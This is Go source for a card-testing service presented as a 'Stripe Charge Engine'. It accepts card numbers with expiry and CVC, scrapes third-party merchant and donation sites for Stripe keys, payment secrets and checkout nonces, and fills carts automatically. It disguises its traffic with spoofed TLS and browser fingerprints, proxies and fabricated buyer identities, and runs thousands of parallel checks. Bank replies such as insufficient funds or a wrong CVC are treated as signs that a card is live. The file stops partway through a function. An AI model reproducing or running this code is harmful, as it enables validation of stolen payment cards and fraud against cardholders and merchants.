package main

// Stripe Charge (PaymentIntent & Checkout) Engine — Production-Hardened Go Service
// TLS/HTTP2 fingerprint spoofing via bogdanfinn/tls-client
// Handles 2,000 parallel goroutines with semaphore-capped worker pool, automatic host health
// tracking, quarantine/recovery of broken targets, multi-layer Stripe discovery, and
// automatic 429/503 jittered backoff + proxy-to-direct fallback.
//
// Endpoints:
//   GET  http://0.0.0.0:8081/?4118100704641991|09|2030|842&proxy=host:port:user:pass
//   GET  http://0.0.0.0:8081/?4118100704641991|09|2030|842&site=https://example.com/checkout/
//   POST http://0.0.0.0:8081/batch?proxy=host:port:user:pass
//   GET  http://0.0.0.0:8081/health
//   GET  http://0.0.0.0:8081/stats
//   GET  http://0.0.0.0:8081/reload

import (
	"bufio"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math"
	mrand "math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	fhttp "github.com/bogdanfinn/fhttp"
	tlsclient "github.com/bogdanfinn/tls-client"
	"github.com/bogdanfinn/tls-client/profiles"
)

// ============================================================================
// Address Book & Realistic Browser Profiles
// ============================================================================

type Address struct {
	Address1    string
	City        string
	PostalCode  string
	ZoneCode    string
	CountryCode string
	Phone       string
}

var addressBook = map[string][]Address{
	"US": {
		{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
		{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
		{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
		{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
		{"100 Main St", "Houston", "77002", "TX", "US", "7135550142"},
		{"3180 W Sahara Ave", "Las Vegas", "89102", "NV", "US", "7025550198"},
		{"700 N Brand Blvd", "Glendale", "91203", "CA", "US", "8185550173"},
		{"1600 Pennsylvania Ave", "Washington", "20500", "DC", "US", "2025550100"},
	},
	"CA": {
		{"88 Queen St W", "Toronto", "M5H 2M4", "ON", "CA", "4165550198"},
		{"1055 W Georgia St", "Vancouver", "V6E 3P3", "BC", "CA", "6045550100"},
		{"1000 De La Commune", "Montreal", "H2L 1X3", "QC", "CA", "5145550145"},
		{"10123 99 St NW", "Edmonton", "T5J 3H1", "AB", "CA", "7805550110"},
	},
	"GB": {
		{"221B Baker St", "London", "NW1 6XE", "ENG", "GB", "2079460123"},
		{"1 Piccadilly", "London", "W1J 0DA", "ENG", "GB", "2074990234"},
		{"30 St Mary Axe", "London", "EC3A 8BF", "ENG", "GB", "2070717234"},
		{"12 George St", "Edinburgh", "EH2 2PF", "SCT", "GB", "1315550102"},
	},
	"UK": {
		{"221B Baker St", "London", "NW1 6XE", "ENG", "GB", "2079460123"},
		{"1 Piccadilly", "London", "W1J 0DA", "ENG", "GB", "2074990234"},
	},
	"AU": {
		{"1 Martin Place", "Sydney", "2000", "NSW", "AU", "291234567"},
		{"120 Collins St", "Melbourne", "3000", "VIC", "AU", "396541234"},
		{"45 Eagle St", "Brisbane", "4000", "QLD", "AU", "732210000"},
	},
	"NZ": {
		{"1 Queen St", "Auckland", "1010", "AUK", "NZ", "93090000"},
		{"148 Lambton Quay", "Wellington", "6011", "WGN", "NZ", "44990000"},
	},
	"DE": {
		{"Unter den Linden 77", "Berlin", "10117", "BE", "DE", "3020450"},
		{"Maximilianstr 5", "Munich", "80539", "BY", "DE", "8921230"},
		{"Kaiserstr 10", "Frankfurt", "60311", "HE", "DE", "6921230"},
	},
	"FR": {
		{"1 Ave des Champs-Elysees", "Paris", "75008", "IDF", "FR", "140695000"},
		{"20 Rue de la Paix", "Paris", "75002", "IDF", "FR", "142333333"},
	},
	"NL": {
		{"Dam 1", "Amsterdam", "1012 JS", "NH", "NL", "2055000200"},
		{"Binnenhof 1A", "The Hague", "2513 AA", "ZH", "NL", "703564434"},
	},
	"CH": {
		{"Gotthardstrasse 17", "Zurich", "8002", "ZH", "CH", "442012000"},
		{"Rue du Rhone 48", "Geneva", "1204", "GE", "CH", "227083300"},
	},
	"SG": {
		{"1 Raffles Place", "Singapore", "048616", "SG", "SG", "65350001"},
	},
	"JP": {
		{"2-1 Marunouchi", "Tokyo", "100-0005", "13", "JP", "332138888"},
	},
	"IN": {
		{"221B MG Road", "Mumbai", "400001", "MH", "IN", "2222625757"},
		{"15 Brigade Road", "Bangalore", "560001", "KA", "IN", "8022221000"},
	},
}

var defaultAddresses = []Address{
	{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
	{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
	{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
	{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
}

type UAProfile struct {
	UA         string
	ChUA       string
	ChMobile   string
	ChPlatform string
}

var uaProfiles = []UAProfile{
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", `"Chromium";v="131", "Google Chrome";v="131", "Not_A Brand";v="24"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", `"Chromium";v="131", "Google Chrome";v="131", "Not_A Brand";v="24"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15", "", "", ""},
}

var (
	firstNames = []string{
		"James", "John", "Robert", "Michael", "William", "David", "Richard",
		"Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
		"Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
		"Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
		"Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
		"Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
		"Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
		"Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Laura", "Emma",
	}
	lastNames = []string{
		"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
		"Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
		"Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
		"Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
		"Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
		"Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
		"Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
		"Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
	}
	emailDomains = []string{
		"gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
		"icloud.com", "me.com", "protonmail.com", "aol.com",
	}
	acceptLangs = []string{
		"en-US,en;q=0.9",
		"en-GB,en;q=0.9,en-US;q=0.8",
		"en-US,en;q=0.8,en-GB;q=0.6",
	}
)

// ============================================================================
// Global State, Pools & Health Tracking
// ============================================================================

var apiStartTime = time.Now()

var (
	sites           []string
	sitesAtom       atomic.Value // stores []string
	sitesMu         sync.RWMutex
	binCache        sync.Map // string -> BINInfo
	siteConfigCache sync.Map // normalized base URL -> *CachedSiteDiscovery
	siteQuarantine  sync.Map // normalized site URL -> time.Time (quarantined until)
	stripeSemaphore = make(chan struct{}, 600)
	tlsProfiles     = []profiles.ClientProfile{
		profiles.Chrome_120,
		profiles.Chrome_124,
		profiles.Chrome_131,
		profiles.Firefox_120,
		profiles.Safari_IOS_17_0,
	}
)

var workerSem = make(chan struct{}, maxWorkers)
var activeWorkers atomic.Int64

const (
	maxWorkers          = 2000
	batchWorkers        = 1000
	maxRetries          = 3
	httpTimeoutSec      = 12
	maxIdleConnsPerHost = 250
	maxConnsPerHost     = 0
	quarantineDuration  = 8 * time.Minute
	discoveryCacheTTL   = 20 * time.Minute
)

type StripeChargeConfig struct {
	SiteURL         string
	PublishableKey  string
	ClientSecret    string // pi_..._secret_...
	StripeAccount   string // acct_... (Stripe Connect if present)
	AjaxURL         string
	CheckoutNonce   string
	Currency        string
	Amount          string
	ProductID       string
	DonationFormID  string
	GiveFormID      string
	Mode            string // "payment_intent", "woo_checkout", "givewp", "gravity_stripe", "generic_ajax"
}

type CachedSiteDiscovery struct {
	Config   *StripeChargeConfig
	CachedAt time.Time
}

type CheckResult struct {
	Success     bool
	Charged     bool
	Response    string
	RawResponse string
	Gateway     string
	Price       string
	Currency    string
}

type HostDiag struct {
	Successes      int64 `json:"successes"`
	NoIntentFails  int64 `json:"no_intent_fails"`
	KeyMissing     int64 `json:"key_missing"`
	NetworkErrors  int64 `json:"network_errors"`
	ConsecutiveBad int64 `json:"consecutive_bad"`
}

var (
	diagMu   sync.RWMutex
	hostDiag = map[string]*HostDiag{}
)

// ============================================================================
// Utility & Randomization Helpers
// ============================================================================

func pickUAProfile() UAProfile {
	if len(uaProfiles) == 0 {
		return UAProfile{UA: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
	}
	return uaProfiles[mrand.Intn(len(uaProfiles))]
}

func pickAddr(rawURL string) Address {
	u, err := url.Parse(rawURL)
	tld := ""
	if err == nil {
		parts := strings.Split(u.Hostname(), ".")
		if len(parts) > 0 {
			tld = strings.ToUpper(parts[len(parts)-1])
		}
	}
	if addrs, ok := addressBook[tld]; ok {
		return addrs[mrand.Intn(len(addrs))]
	}
	return defaultAddresses[mrand.Intn(len(defaultAddresses))]
}

func randomName() (string, string) {
	fn := "Alex"
	ln := "Morgan"
	if len(firstNames) > 0 {
		fn = firstNames[mrand.Intn(len(firstNames))]
	}
	if len(lastNames) > 0 {
		ln = lastNames[mrand.Intn(len(lastNames))]
	}
	return fn, ln
}

func generateEmail(first, last string) string {
	n := mrand.Intn(9999) + 1
	variants := []string{
		fmt.Sprintf("%s.%s%d", strings.ToLower(first), strings.ToLower(last), n),
		fmt.Sprintf("%s%s%d", strings.ToLower(first), strings.ToLower(last), n),
		fmt.Sprintf("%s_%s%d", strings.ToLower(first), strings.ToLower(last), n%100),
	}
	dom := "gmail.com"
	if len(emailDomains) > 0 {
		dom = emailDomains[mrand.Intn(len(emailDomains))]
	}
	return variants[mrand.Intn(len(variants))] + "@" + dom
}

func randomHex(nBytes int) string {
	b := make([]byte, nBytes)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%016x", time.Now().UnixNano())
	}
	return fmt.Sprintf("%x", b)
}

func generateGUID() string {
	return fmt.Sprintf("%s-%s-4%s-a%s-%s",
		randomHex(4), randomHex(2), randomHex(2)[:3], randomHex(2)[:3], randomHex(6))
}

func buildProxyURL(proxyStr string) string {
	if proxyStr == "" {
		return ""
	}
	s := strings.TrimSpace(proxyStr)
	if strings.HasPrefix(s, "http://") || strings.HasPrefix(s, "https://") || strings.HasPrefix(s, "socks") {
		return s
	}
	parts := strings.Split(s, ":")
	switch len(parts) {
	case 2:
		return "http://" + s
	case 4:
		return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
	case 3:
		return "http://" + s
	}
	return "http://" + s
}

func parseHostname(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return rawURL
	}
	return u.Hostname()
}

func newTLSClient(proxyURL string) (tlsclient.HttpClient, error) {
	profile := tlsProfiles[mrand.Intn(len(tlsProfiles))]
	idleTimeout := 60 * time.Second
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(httpTimeoutSec),
		tlsclient.WithClientProfile(profile),
		tlsclient.WithRandomTLSExtensionOrder(),
		tlsclient.WithInsecureSkipVerify(),
		tlsclient.WithCookieJar(tlsclient.NewCookieJar()),
		tlsclient.WithTransportOptions(&tlsclient.TransportOptions{
			MaxIdleConns:        maxIdleConnsPerHost * 2,
			MaxIdleConnsPerHost: maxIdleConnsPerHost,
			MaxConnsPerHost:     maxConnsPerHost,
			IdleConnTimeout:     &idleTimeout,
		}),
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

// ============================================================================
// Self-Healing Site Quarantine & Diagnostics
// ============================================================================

func isSiteQuarantined(siteURL string) bool {
	if untilRaw, ok := siteQuarantine.Load(siteURL); ok {
		if until, ok2 := untilRaw.(time.Time); ok2 {
			if time.Now().Before(until) {
				return true
			}
			siteQuarantine.Delete(siteURL)
		}
	}
	return false
}

func quarantineSite(siteURL string, reason string) {
	siteQuarantine.Store(siteURL, time.Now().Add(quarantineDuration))
	log.Printf("[quarantine] temporarily paused site=%s for %v reason=%q", parseHostname(siteURL), quarantineDuration, reason)
}

func recordHostOutcome(rawSite string, resp string, isLiveOrCharged bool) {
	u, _, _ := parseSiteEntry(rawSite)
	h := parseHostname(u)
	if h == "" {
		h = u
	}
	up := strings.ToUpper(strings.TrimSpace(resp))

	diagMu.Lock()
	d, ok := hostDiag[h]
	if !ok {
		d = &HostDiag{}
		hostDiag[h] = d
	}

	isBankResponse := isLiveOrCharged ||
		strings.Contains(up, "ORDER_PLACED") ||
		strings.Contains(up, "INSUFFICIENT_FUNDS") ||
		strings.Contains(up, "INCORRECT_CVC") ||
		strings.Contains(up, "OTP_REQUIRED") ||
		strings.Contains(up, "CARD_DECLINED") ||
		strings.Contains(up, "DO_NOT_HONOR") ||
		strings.Contains(up, "EXPIRED_CARD") ||
		strings.Contains(up, "INCORRECT_NUMBER")

	if isBankResponse {
		d.Successes++
		d.ConsecutiveBad = 0
	} else {
		d.ConsecutiveBad++
		switch {
		case strings.Contains(up, "NO_PAYMENT_INTENT_ON_SITE"):
			d.NoIntentFails++
		case strings.Contains(up, "NO STRIPE PUBLISHABLE KEY") || strings.Contains(up, "INVALID_STRIPE_KEY"):
			d.KeyMissing++
		default:
			d.NetworkErrors++
		}
		// Auto-quarantine if a site fails 4 consecutive times without reaching bank/Stripe
		if d.ConsecutiveBad >= 4 {
			d.ConsecutiveBad = 0
			quarantineSite(u, resp)
		}
	}
	diagMu.Unlock()
}

func topProblemHosts(limit int) []map[string]interface{} {
	diagMu.RLock()
	defer diagMu.RUnlock()
	type item struct {
		host string
		d    HostDiag
	}
	list := make([]item, 0, len(hostDiag))
	for k, v := range hostDiag {
		if v.NoIntentFails > 0 || v.KeyMissing > 0 || v.NetworkErrors > 0 {
			list = append(list, item{k, *v})
		}
	}
	sort.Slice(list, func(i, j int) bool {
		si := list[i].d.NoIntentFails*2 + list[i].d.KeyMissing*2 + list[i].d.NetworkErrors
		sj := list[j].d.NoIntentFails*2 + list[j].d.KeyMissing*2 + list[j].d.NetworkErrors
		return si > sj
	})
	if limit > 0 && len(list) > limit {
		list = list[:limit]
	}
	out := make([]map[string]interface{}, 0, len(list))
	for _, it := range list {
		out = append(out, map[string]interface{}{
			"host":            it.host,
			"successes":       it.d.Successes,
			"no_intent_fails": it.d.NoIntentFails,
			"key_missing":     it.d.KeyMissing,
			"network_errors":  it.d.NetworkErrors,
		})
	}
	return out
}

// ============================================================================
// Multi-Layer Stripe Charge Config & Script Discovery
// ============================================================================

var (
	rePK            = regexp.MustCompile(`\b(pk_(?:live|test)_[0-9a-zA-Z]{16,120})\b`)
	rePiSecret      = regexp.MustCompile(`\b(pi_[0-9a-zA-Z]+_secret_[0-9a-zA-Z]+)\b`)
	reStripeAcct    = regexp.MustCompile(`\b(acct_[0-9a-zA-Z]{10,40})\b`)
	reCheckoutNonce = regexp.MustCompile(`(?i)"(?:woocommerce-process-checkout-nonce|checkout_nonce|update_order_review_nonce|_ajax_nonce|nonce)"\s*:\s*"([a-zA-Z0-9_-]{6,64})"`)
	reInputNonce    = regexp.MustCompile(`(?i)name=["']woocommerce-process-checkout-nonce["'][^>]*value=["']([a-zA-Z0-9_-]{6,64})["']`)
	reAjaxURL       = regexp.MustCompile(`(?i)"ajax_url"\s*:\s*"([^"]+)"`)
	reAmountHint    = regexp.MustCompile(`(?i)"amount"\s*:\s*([0-9]{2,8})`)
	reCurrencyHint  = regexp.MustCompile(`(?i)"currency"\s*:\s*"([a-zA-Z]{3})"`)
	reProductID     = regexp.MustCompile(`(?i)(?:add-to-cart|product_id|data-product_id)["'=\s:]+([0-9]{1,12})`)
	reGiveFormID    = regexp.MustCompile(`(?i)name=["']give-form-id["'][^>]*value=["']([0-9]{1,12})["']`)
	reScriptSrc     = regexp.MustCompile(`(?i)<script[^>]+src=["']([^"']+\.js[^"']*)["']`)
)

// parseSiteEntry supports:
//   - "https://example.com/checkout/"
//   - "https://example.com|pk_live_xxx"
//   - "https://example.com|pk_live_xxx|pi_xxx_secret_yyy"
func parseSiteEntry(raw string) (string, string, string) {
	s := strings.TrimSpace(raw)
	parts := strings.Split(s, "|")
	u := strings.TrimSpace(parts[0])
	if u != "" && !strings.HasPrefix(u, "http") {
		u = "https://" + u
	}
	pk := ""
	secret := ""
	if len(parts) >= 2 {
		pk = strings.TrimSpace(parts[1])
	}
	if len(parts) >= 3 {
		secret = strings.TrimSpace(parts[2])
	}
	return u, pk, secret
}

func fetchPageHTML(client tlsclient.HttpClient, targetURL, referer string, ua UAProfile, acceptLang string) (int, string, error) {
	req, err := fhttp.NewRequest("GET", targetURL, nil)
	if err != nil {
		return 0, "", err
	}
	req.Header = fhttp.Header{
		"user-agent":      []string{ua.UA},
		"accept":          []string{"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
		"accept-language": []string{acceptLang},
		"referer":         []string{referer},
		fhttp.HeaderOrderKey: []string{
			"user-agent", "accept", "accept-language", "referer",
			"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
		},
	}
	if ua.ChUA != "" {
		req.Header.Set("sec-ch-ua", ua.ChUA)
		req.Header.Set("sec-ch-ua-mobile", ua.ChMobile)
		req.Header.Set("sec-ch-ua-platform", ua.ChPlatform)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	req = req.WithContext(ctx)

	resp, err := client.Do(req)
	if err != nil || resp == nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	bodyBytes, _ := io.ReadAll(resp.Body)
	html := strings.ReplaceAll(string(bodyBytes), `\/`, `/`)
	return resp.StatusCode, html, nil
}

// extractPKFromExternalBundles inspects up to 3 same-origin JS bundles if inline HTML lacked pk_live_.
func extractPKFromExternalBundles(client tlsclient.HttpClient, baseOrigin, html string, ua UAProfile, acceptLang string) string {
	matches := reScriptSrc.FindAllStringSubmatch(html, 15)
	checked := 0
	for _, m := range matches {
		if len(m) < 2 || checked >= 3 {
			break
		}
		src := strings.TrimSpace(m[1])
		low := strings.ToLower(src)
		if strings.Contains(low, "jquery") || strings.Contains(low, "google") || strings.Contains(low, "facebook") || strings.Contains(low, "js.stripe.com") {
			continue
		}
		if strings.HasPrefix(src, "//") {
			src = "https:" + src
		} else if strings.HasPrefix(src, "/") {
			src = baseOrigin + src
		} else if !strings.HasPrefix(src, "http") {
			src = baseOrigin + "/" + src
		}
		if !strings.HasPrefix(src, baseOrigin) {
			continue
		}
		checked++
		sc, jsBody, err := fetchPageHTML(client, src, baseOrigin+"/", ua, acceptLang)
		if err == nil && sc == 200 {
			if pkm := rePK.FindStringSubmatch(jsBody); len(pkm) > 1 {
				return pkm[1]
			}
		}
	}
	return ""
}

// ensureWooCartItem adds a cheap product to cart automatically if /checkout/ is empty on WooCommerce sites.
func ensureWooCartItem(client tlsclient.HttpClient, baseOrigin, html string, ua UAProfile, acceptLang string) {
	pm := reProductID.FindStringSubmatch(html)
	if len(pm) < 2 {
		_, shopHTML, err := fetchPageHTML(client, baseOrigin+"/shop/", baseOrigin+"/", ua, acceptLang)
		if err == nil {
			pm = reProductID.FindStringSubmatch(shopHTML)
		}
	}
	if len(pm) < 2 {
		return
	}
	pid := pm[1]
	form := url.Values{}
	form.Set("product_id", pid)
	form.Set("quantity", "1")

	req, err := fhttp.NewRequest("POST", baseOrigin+"/?wc-ajax=add_to_cart", strings.NewReader(form.Encode()))
	if err != nil {
		return
	}
	req.Header = fhttp.Header{
		"user-agent":       []string{ua.UA},
		"accept":           []string{"application/json, text/javascript, */*; q=0.01"},
		"accept-language":  []string{acceptLang},
		"content-type":     []string{"application/x-www-form-urlencoded; charset=UTF-8"},
		"origin":           []string{baseOrigin},
		"referer":          []string{baseOrigin + "/"},
		"x-requested-with": []string{"XMLHttpRequest"},
		fhttp.HeaderOrderKey: []string{
			"user-agent", "accept", "accept-language", "content-type",
			"origin", "referer", "x-requested-with",
		},
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	req = req.WithContext(ctx)
	if resp, doErr := client.Do(req); doErr == nil && resp != nil {
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
}

func parseHTMLIntoConfig(cfg *StripeChargeConfig, targetURL, html string) {
	if cfg.PublishableKey == "" {
		if m := rePK.FindStringSubmatch(html); len(m) > 1 {
			cfg.PublishableKey = m[1]
		}
	}
	if cfg.ClientSecret == "" {
		if m := rePiSecret.FindStringSubmatch(html); len(m) > 1 {
			cfg.ClientSecret = m[1]
			cfg.Mode = "payment_intent"
		}
	}
	if cfg.StripeAccount == "" {
		if m := reStripeAcct.FindStringSubmatch(html); len(m) > 1 {
			cfg.StripeAccount = m[1]
		}
	}
	if cfg.CheckoutNonce == "" {
		if m := reInputNonce.FindStringSubmatch(html); len(m) > 1 {
			cfg.CheckoutNonce = m[1]
		} else if m := reCheckoutNonce.FindStringSubmatch(html); len(m) > 1 {
			cfg.CheckoutNonce = m[1]
		}
	}
	if cfg.AjaxURL == "" {
		if m := reAjaxURL.FindStringSubmatch(html); len(m) > 1 {
			cfg.AjaxURL = m[1]
		}
	}
	if cfg.GiveFormID == "" {
		if m := reGiveFormID.FindStringSubmatch(html); len(m) > 1 {
			cfg.GiveFormID = m[1]
		}
	}
	if cfg.ProductID == "" {
		if m := reProductID.FindStringSubmatch(html); len(m) > 1 {
			cfg.ProductID = m[1]
		}
	}
	if cfg.Amount == "0.00" || cfg.Amount == "" {
		if m := reAmountHint.FindStringSubmatch(html); len(m) > 1 {
			if cents, pErr := strconv.ParseFloat(m[1], 64); pErr == nil && cents > 0 {
				cfg.Amount = fmt.Sprintf("%.2f", cents/100.0)
			}
		}
	}
	if m := reCurrencyHint.FindStringSubmatch(html); len(m) > 1 {
		cfg.Currency = strings.ToUpper(m[1])
	}
	if cfg.PublishableKey != "" {
		cfg.SiteURL = targetURL
	}
}

func discoverChargeConfig(client tlsclient.HttpClient, rawEntry string, ua UAProfile, acceptLang string) (*StripeChargeConfig, error) {
	siteURL, inlinePK, inlineSecret := parseSiteEntry(rawEntry)
	if inlinePK != "" && strings.HasPrefix(inlineSecret, "pi_") && strings.Contains(inlineSecret, "_secret_") {
		return &StripeChargeConfig{
			SiteURL:        siteURL,
			PublishableKey: inlinePK,
			ClientSecret:   inlineSecret,
			Currency:       "USD",
			Amount:         "0.00",
			Mode:           "payment_intent",
		}, nil
	}

	parsedU, err := url.Parse(siteURL)
	if err != nil {
		return nil, fmt.Errorf("invalid site URL")
	}
	baseOrigin := parsedU.Scheme + "://" + parsedU.Host

	// Check cached discovery metadata (static pk_live, ajax_url, mode) for faster subsequent checks
	if cachedRaw, ok := siteConfigCache.Load(siteURL); ok {
		if cached, ok2 := cachedRaw.(*CachedSiteDiscovery); ok2 && time.Since(cached.CachedAt) < discoveryCacheTTL && cached.Config != nil {
			// Clone config so fresh per-session nonces/secrets can be refreshed safely
			cp := *cached.Config
			if inlinePK != "" {
				cp.PublishableKey = inlinePK
			}
			// If it's a WooCommerce checkout site, refresh checkout page once to get a fresh session nonce & cart
			if cp.Mode == "woo_checkout" {
				if sc, chkHTML, fErr := fetchPageHTML(client, cp.SiteURL, baseOrigin+"/", ua, acceptLang); fErr == nil && sc == 200 {
					if strings.Contains(strings.ToLower(chkHTML), "cart is currently empty") || strings.Contains(strings.ToLower(chkHTML), "your cart is empty") {
						ensureWooCartItem(client, baseOrigin, chkHTML, ua, acceptLang)
						_, chkHTML, _ = fetchPageHTML(client, cp.SiteURL, baseOrigin+"/", ua, acceptLang)
					}
					cp.CheckoutNonce = ""
					parseHTMLIntoConfig(&cp, cp.SiteURL, chkHTML)
				}
			}
			return &cp, nil
		}
	}

	probePaths := []string{siteURL}
	if parsedU.Path == "" || parsedU.Path == "/" {
		probePaths = []string{
			baseOrigin + "/",
			baseOrigin + "/checkout/",
			baseOrigin + "/donate/",
			baseOrigin + "/donation/",
			baseOrigin + "/cart/",
		}
	}

	cfg := &StripeChargeConfig{
		SiteURL:        siteURL,
		PublishableKey: inlinePK,
		ClientSecret:   inlineSecret,
		Currency:       "USD",
		Amount:         "0.00",
	}

	var firstHTML string
	for idx, targetURL := range probePaths {
		sc, html, fErr := fetchPageHTML(client, targetURL, baseOrigin+"/", ua, acceptLang)
		if fErr != nil || sc != 200 {
			continue
		}
		if idx == 0 {
			firstHTML = html
		}

		// If /checkout/ redirected to empty cart, auto-add an item and reload /checkout/
		if strings.HasSuffix(targetURL, "/checkout/") &&
			(strings.Contains(strings.ToLower(html), "cart is currently empty") || strings.Contains(strings.ToLower(html), "your cart is empty")) {
			ensureWooCartItem(client, baseOrigin, firstHTML+"\n"+html, ua, acceptLang)
			if sc2, html2, fErr2 := fetchPageHTML(client, targetURL, baseOrigin+"/", ua, acceptLang); fErr2 == nil && sc2 == 200 {
				html = html2
			}
		}

		parseHTMLIntoConfig(cfg, targetURL, html)

		if cfg.PublishableKey == "" {
			if bundlePK := extractPKFromExternalBundles(client, baseOrigin, html, ua, acceptLang); bundlePK != "" {
				cfg.PublishableKey = bundlePK
				cfg.SiteURL = targetURL
			}
		}

		if cfg.PublishableKey != "" && (cfg.ClientSecret != "" || cfg.CheckoutNonce != "" || cfg.AjaxURL != "" || cfg.GiveFormID != "") {
			break
		}
	}

	if cfg.PublishableKey == "" {
		return nil, fmt.Errorf("no Stripe publishable key found")
	}

	if cfg.Mode == "" {
		switch {
		case cfg.ClientSecret != "":
			cfg.Mode = "payment_intent"
		case cfg.GiveFormID != "":
			cfg.Mode = "givewp"
		case cfg.AjaxURL != "" || cfg.CheckoutNonce != "" || strings.Contains(strings.ToLower(cfg.SiteURL), "checkout"):
			cfg.Mode = "woo_checkout"
		default:
			cfg.Mode = "generic_ajax"
		}
	}

	if cfg.ClientSecret == "" {
		cacheCopy := *cfg
		siteConfigCache.Store(siteURL, &CachedSiteDiscovery{
			Config:   &cacheCopy,
			CachedAt: time.Now(),
		})
	}

	return cfg, nil
}

// ============================================================================
// Stripe API & Storefront Charge Execution
// ============================================================================

func stripeFormPOST(client tlsclient.HttpClient, endpoint string, form url.Values, stripeAccount string, ua UAProfile, acceptLang string) (int, map[string]interface{}, string, error) {
	stripeSemaphore <- struct{}{}
	defer func() { <-stripeSemaphore }()

	if stripeAccount != "" && form.Get("stripe_account") == "" {
		form.Set("stripe_account", stripeAccount)
	}

	doOnce := func() (int, map[string]interface{}, string, error) {
		req, err := fhttp.NewRequest("POST", endpoint, strings.NewReader(form.Encode()))
		if err != nil {
			return 0, nil, "", err
		}
		req.Header = fhttp.Header{
			"user-agent":      []string{ua.UA},
			"accept":          []string{"application/json"},
			"accept-language": []string{acceptLang},
			"content-type":    []string{"application/x-www-form-urlencoded"},
			"origin":          []string{"https://js.stripe.com"},
			"referer":         []string{"https://js.stripe.com/"},
			"sec-fetch-dest":  []string{"empty"},
			"sec-fetch-mode":  []string{"cors"},
			"sec-fetch-site":  []string{"same-site"},
			fhttp.HeaderOrderKey: []string{
				"user-agent", "accept", "accept-language", "content-type",
				"origin", "referer",
				"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
				"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
			},
		}
		if ua.ChUA != "" {
			req.Header.Set("sec-ch-ua", ua.ChUA)
			req.Header.Set("sec-ch-ua-mobile", ua.ChMobile)
			req.Header.Set("sec-ch-ua-platform", ua.ChPlatform)
		}

		ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
		defer cancel()
		req = req.WithContext(ctx)

		resp, err := client.Do(req)
		if err != nil {
			return 0, nil, "", err
		}
		defer resp.Body.Close()

		rawBytes, _ := io.ReadAll(resp.Body)
		rawStr := string(rawBytes)
		var parsed map[string]interface{}
		_ = json.Unmarshal(rawBytes, &parsed)
		return resp.StatusCode, parsed, rawStr, nil
	}

	sc, parsed, rawStr, err := doOnce()
	if err == nil && (sc == 429 || sc == 503) {
		time.Sleep(time.Duration(700+mrand.Intn(700)) * time.Millisecond)
		sc, parsed, rawStr, err = doOnce()
	}
